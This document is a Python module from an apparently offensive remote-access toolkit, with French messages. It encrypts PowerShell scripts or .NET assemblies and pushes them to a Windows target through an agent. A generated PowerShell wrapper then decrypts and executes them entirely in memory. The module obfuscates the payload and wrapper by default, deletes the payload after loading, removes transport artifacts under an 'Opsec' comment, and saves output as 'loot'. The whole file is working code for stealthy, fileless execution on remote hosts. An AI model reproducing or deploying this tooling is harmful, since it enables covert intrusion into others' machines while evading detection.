import base64
import io
import json
import os
import secrets
import tempfile
import time
import zipfile
from pathlib import Path

from . import color
from .agent import AgentClient
from .util import ensure_dirs, ps_quote

PAYLOAD_MAGIC = b"AIRDP-MEM-1\n"


def _aes_encrypt(key, iv, data):
    import hashlib, hmac
    from cryptography.hazmat.primitives import padding
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

    padder = padding.PKCS7(128).padder()
    padded = padder.update(data) + padder.finalize()
    enc = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
    ct = enc.update(padded) + enc.finalize()
    mac = hmac.new(key, iv + ct, hashlib.sha256).digest()
    return ct + mac


def _aes_decrypt(key, iv, data):
    import hashlib, hmac
    from cryptography.hazmat.primitives import padding
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

    if len(data) < 32:
        raise RuntimeError("payload trop court (HMAC manquant)")
    ct, mac_recv = data[:-32], data[-32:]
    mac_calc = hmac.new(key, iv + ct, hashlib.sha256).digest()
    if not hmac.compare_digest(mac_recv, mac_calc):
        raise RuntimeError("HMAC invalide: payload altéré")
    dec = Cipher(algorithms.AES(key), modes.CBC(iv)).decryptor()
    padded = dec.update(ct) + dec.finalize()
    unpadder = padding.PKCS7(128).unpadder()
    return unpadder.update(padded) + unpadder.finalize()


def _kind_for(path, kind=None):
    if kind and kind != "auto":
        return kind.lower()
    p = str(path).lower()
    if p.endswith(".ps1"):
        return "powershell"
    if p.endswith(".dll") or p.endswith(".exe"):
        return "dotnet"
    return "dotnet"


def build_zip_bytes(source, entry=None, kind="auto", deps=None, assembly_type=None, method=None):
    source = Path(source).expanduser()
    if not source.is_file():
        raise RuntimeError(f"source introuvable: {source}")
    entries = {}
    if zipfile.is_zipfile(source):
        with zipfile.ZipFile(source, "r") as z:
            for n in z.namelist():
                if n.endswith("/") or n == "manifest.json":
                    continue
                entries[n] = z.read(n)
        entry = entry or next((n for n in entries if n.lower().endswith(".exe")), None)
        entry = entry or next((n for n in entries if n.lower().endswith((".dll", ".ps1"))), None)
        if not entry or entry not in entries:
            raise RuntimeError(f"entrée introuvable dans {source}")
    else:
        name = source.name
        entries[name] = source.read_bytes()
        entry = entry or name
        for d in deps or []:
            dp = Path(d).expanduser()
            if not dp.is_file():
                raise RuntimeError(f"dépendance introuvable: {dp}")
            entries[dp.name] = dp.read_bytes()
    if not entry:
        raise RuntimeError("entrée mémoire absente")
    k = _kind_for(entry, kind)
    if k == "powershell" and entry.lower().endswith(".ps1") and entry in entries:
        if os.environ.get("AIRDP_NO_OBFUSCATE", "").strip().lower() not in ("1", "true", "yes", "on"):
            try:
                from .obfuscate import obfuscate_powershell

                txt = entries[entry].decode("utf-8-sig")
                entries[entry] = obfuscate_powershell(txt, add_aliases=True, use_ast=True).encode("utf-8")
            except Exception:
                pass
    manifest = {
        "version": 1,
        "kind": k,
        "entry": entry,
        "assembly_type": assembly_type,
        "method": method,
        "deps": sorted(n for n in entries if n != entry and n.lower().endswith(".dll")),
    }
    bio = io.BytesIO()
    with zipfile.ZipFile(bio, "w", compression=zipfile.ZIP_DEFLATED, compresslevel=6) as z:
        zi = zipfile.ZipInfo("manifest.json", date_time=(2020, 1, 1, 0, 0, 0))
        zi.compress_type = zipfile.ZIP_DEFLATED
        z.writestr(zi, json.dumps(manifest, ensure_ascii=False))
        for name, data in entries.items():
            zi = zipfile.ZipInfo(name, date_time=(2020, 1, 1, 0, 0, 0))
            zi.compress_type = zipfile.ZIP_DEFLATED
            zi.external_attr = 0o644 << 16
            z.writestr(zi, data)
    return bio.getvalue(), manifest


def encrypt_source(source, entry=None, kind="auto", deps=None, assembly_type=None, method=None):
    zip_bytes, manifest = build_zip_bytes(
        source, entry=entry, kind=kind, deps=deps, assembly_type=assembly_type, method=method
    )
    key = os.urandom(32)
    iv = os.urandom(16)
    ct = _aes_encrypt(key, iv, zip_bytes)
    return ct, manifest, key, iv


def _mem_wrapper(manifest, argv, log_name, done_name, payload_path, key, iv, delete_payload=True):
    entry = manifest["entry"]
    kind = manifest["kind"]
    asm_type = manifest.get("assembly_type") or ""
    method = manifest.get("method") or ""
    argv_literal = "@(" + ",".join(ps_quote(str(a)) for a in (argv or [])) + ")"
    key_b64 = base64.b64encode(key).decode("ascii")
    iv_b64 = base64.b64encode(iv).decode("ascii")
    lines = [
        "$ErrorActionPreference = 'Continue'",
        f"$log = '\\\\tsclient\\airdp\\xfer\\{log_name}'",
        f"$done = '\\\\tsclient\\airdp\\xfer\\{done_name}'",
        f"$payloadPath = {ps_quote(payload_path)}",
        f"$entryName = {ps_quote(entry)}",
        f"$kind = {ps_quote(kind)}",
        f"$asmType = {ps_quote(asm_type)}",
        f"$asmMethod = {ps_quote(method)}",
        f"$keyB64 = {ps_quote(key_b64)}",
        f"$ivB64 = {ps_quote(iv_b64)}",
        f"$argv = [string[]]{argv_literal}",
        "$deletePayload = " + ("$true" if delete_payload else "$false"),
        "$sw = $null; $code = 1",
        "try {",
        "  $enc = [IO.File]::ReadAllBytes($payloadPath)",
        "  if ($deletePayload) { try { Remove-Item -LiteralPath $payloadPath -Force -ErrorAction SilentlyContinue } catch {} }",
        "  if ($enc.Length -lt 32) { throw 'payload trop court' }",
        "  $ct = New-Object byte[] ($enc.Length - 32)",
        "  $macRecv = New-Object byte[] 32",
        "  [Array]::Copy($enc, 0, $ct, 0, $ct.Length)",
        "  [Array]::Copy($enc, $ct.Length, $macRecv, 0, 32)",
        "  $hmac = New-Object System.Security.Cryptography.HMACSHA256",
        "  $hmac.Key = [Convert]::FromBase64String($keyB64)",
        "  $ivBytes = [Convert]::FromBase64String($ivB64)",
        "  $toSign = New-Object byte[] ($ivBytes.Length + $ct.Length)",
        "  [Array]::Copy($ivBytes, 0, $toSign, 0, $ivBytes.Length)",
        "  [Array]::Copy($ct, 0, $toSign, $ivBytes.Length, $ct.Length)",
        "  $macCalc = $hmac.ComputeHash($toSign)",
        "  $ok = $true; for ($i=0;$i -lt 32;$i++) { if ($macRecv[$i] -ne $macCalc[$i]) { $ok = $false; break } }",
        "  if (-not $ok) { throw 'HMAC invalide: payload altere' }",
        "  $enc = $ct",
        "  $aes = New-Object System.Security.Cryptography.AesCryptoServiceProvider",
        "  $aes.Mode = [System.Security.Cryptography.CipherMode]::CBC",
        "  $aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7",
        "  $aes.Key = [Convert]::FromBase64String($keyB64)",
        "  $aes.IV = [Convert]::FromBase64String($ivB64)",
        "  $dec = $aes.CreateDecryptor()",
        "  $in = New-Object IO.MemoryStream(,$enc)",
        "  $cs = New-Object System.Security.Cryptography.CryptoStream($in, $dec, [System.Security.Cryptography.CryptoStreamMode]::Read)",
        "  $out = New-Object IO.MemoryStream",
        "  $cs.CopyTo($out); $cs.Close(); $in.Close()",
        "  $zipBytes = $out.ToArray(); $out.Close()",
        "  Add-Type -AssemblyName System.IO.Compression",
        "  Add-Type -AssemblyName System.IO.Compression.FileSystem",
        "  $zipMs = New-Object IO.MemoryStream(,$zipBytes)",
        "  $archive = New-Object IO.Compression.ZipArchive($zipMs, [IO.Compression.ZipArchiveMode]::Read)",
        "  $entries = @{}",
        "  foreach ($e in $archive.Entries) {",
        "    if ($e.Name -eq 'manifest.json') { continue }",
        "    $ms = New-Object IO.MemoryStream",
        "    $st = $e.Open(); $st.CopyTo($ms); $st.Close()",
        "    $entries[$e.FullName] = $ms.ToArray(); $ms.Close()",
        "  }",
        "  $archive.Dispose(); $zipMs.Close()",
        "  if (-not $entries.ContainsKey($entryName)) { throw ('entree absente: ' + $entryName) }",
        "  if ($kind -eq 'powershell') {",
        "    $scriptText = [Text.Encoding]::UTF8.GetString($entries[$entryName])",
        "    $sb = [ScriptBlock]::Create($scriptText)",
        "    $global:LASTEXITCODE = 0",
        "    $utf8 = New-Object Text.UTF8Encoding($false)",
        "    [IO.File]::WriteAllText($log, '', $utf8)",
        "    & $sb @argv 2>&1 | ForEach-Object { [IO.File]::AppendAllText($log, ([string]$_ + \"`r`n\"), $utf8) }",
        "  } elseif ($kind -eq 'dotnet') {",
        "    foreach ($dn in $entries.Keys) {",
        "      if ($dn -ne $entryName -and $dn.ToLowerInvariant().EndsWith('.dll')) {",
        "        try { [Reflection.Assembly]::Load($entries[$dn]) | Out-Null } catch {}",
        "      }",
        "    }",
        "    $asm = [Reflection.Assembly]::Load($entries[$entryName])",
        "    $bf = [Reflection.BindingFlags] 'Public,Static'",
        "    $loader = $asm.GetType('Costura.AssemblyLoader', $false)",
        "    if ($loader) { $loader.GetMethod('Attach', $bf).Invoke($null, @()) }",
        "    if ($asmType) { $type = $asm.GetType($asmType, $false) } else { $type = $asm.EntryPoint.DeclaringType }",
        "    if (-not $type) { throw ('type introuvable: ' + $asmType) }",
        "    if ($asmMethod) { $m = $type.GetMethod($asmMethod, $bf) } else { $m = $asm.EntryPoint }",
        "    if (-not $m) { throw ('methode introuvable: ' + $asmMethod) }",
        "    $sw = New-Object IO.StreamWriter($log, $false)",
        "    $sw.AutoFlush = $true",
        "    [Console]::SetOut($sw); [Console]::SetError($sw)",
        "    if ($m.GetParameters().Count -eq 0) { $ret = $m.Invoke($null, @()) } else { $ret = $m.Invoke($null, @(,$argv)) }",
        "    if ($ret -and $ret.GetType().FullName -eq 'System.Threading.Tasks.Task') { $ret.Wait() }",
        "    $sw.Flush(); $sw.Close(); $sw = $null",
        "  } else { throw ('kind non supporte: ' + $kind) }",
        "  $code = 0",
        "} catch {",
        "  try { if ($sw) { $sw.Flush(); $sw.Close() } } catch {}",
        "  try { [IO.File]::AppendAllText($log, (\"ERROR: \" + ($_ | Out-String))) } catch {}",
        "  $code = 1",
        "} finally {",
        "  try { if ($deletePayload -and (Test-Path -LiteralPath $payloadPath)) { Remove-Item -LiteralPath $payloadPath -Force -ErrorAction SilentlyContinue } } catch {}",
        "  try { Set-Content -LiteralPath $done -Value $code -Encoding ascii } catch {}",
        "}",
    ]
    return "\n".join(lines) + "\n"


def run_source(
    target,
    source,
    args=None,
    out=None,
    kind="auto",
    entry=None,
    deps=None,
    assembly_type=None,
    method=None,
    timeout=1800.0,
    save_loot=True,
    client=None,
):
    out = out or color.default_out
    client = client or AgentClient(target)
    if not client.alive(max_age=10.0):
        raise RuntimeError("Windows agent is not responding")
    from .playbook import _loot_dir, _start_wrapper, _stream_files
    from .transfer import agent_push_file, win_temp_dir

    ct, manifest, key, iv = encrypt_source(
        source,
        entry=entry,
        kind=kind,
        deps=deps,
        assembly_type=assembly_type,
        method=method,
    )
    d, share = ensure_dirs(target)
    ts = time.strftime("%Y%m%d_%H%M%S")
    tag = secrets.token_hex(8)
    wrapper = f"mx_{tag}.ps1"
    log_name = f"mx_{tag}.log"
    done_name = f"mx_{tag}.done"
    win_zip = win_temp_dir(client) + f"airdp_{secrets.token_hex(6)}.dat"
    fd, tmp_name = tempfile.mkstemp(prefix="airdp-mem-", suffix=".dat")
    os.close(fd)
    tmp_local = Path(tmp_name)
    tmp_local.write_bytes(ct)
    try:
        agent_push_file(client, target, tmp_local, win_zip, progress=False, timeout=240)
    except Exception:
        try:
            tmp_local.unlink()
        except Exception:
            pass
        raise
    try:
        tmp_local.unlink()
    except Exception:
        pass
    ps = _mem_wrapper(manifest, args or [], log_name, done_name, win_zip, key, iv, delete_payload=True)
    try:
        from .obfuscate import obfuscate_wrapper

        ps = obfuscate_wrapper(ps)
    except Exception:
        pass
    (share / "xfer" / wrapper).write_text(ps, encoding="utf-8")
    for n in (log_name, done_name):
        try:
            (share / "xfer" / n).unlink()
        except Exception:
            pass
    try:
        out(f"[*] Exécution mémoire ({manifest['kind']}) : {manifest['entry']}\n")
        wpid = _start_wrapper(client, wrapper)
        rc = _stream_files(share, log_name, done_name, out, max_wait=timeout)
        try:
            from . import security

            security.audit_log("memexec", target=target, entry=manifest["entry"], kind=manifest["kind"], rc=rc)
        except Exception:
            pass
        if not (share / "xfer" / done_name).exists() and wpid:
            try:
                client.exec(f"taskkill /PID {int(wpid)} /T /F", timeout=10.0)
            except Exception:
                pass
        log_path = share / "xfer" / log_name
        text = log_path.read_text(errors="replace") if log_path.exists() else ""
        saved = None
        if save_loot and text:
            try:
                saved = _loot_dir(target) / f"memexec_{ts}_{tag}.log"
                saved.write_text(text, encoding="utf-8")
                try:
                    os.chmod(saved, 0o600)
                except Exception:
                    pass
                out(f"[+] Log mémoire : {saved}\n")
            except Exception:
                saved = None
        return rc, text, saved, manifest
    finally:
        # Opsec: supprimer les artefacts de transport côté partage et cible.
        for n in (wrapper, log_name, done_name):
            try:
                (share / "xfer" / n).unlink()
            except Exception:
                pass
        try:
            client.exec(f"Remove-Item -LiteralPath {ps_quote(win_zip)} -Force -ErrorAction SilentlyContinue", timeout=10.0)
        except Exception:
            pass


def run_file(target, path, args=None, out=None, **kwargs):
    return run_source(target, path, args=args, out=out, **kwargs)
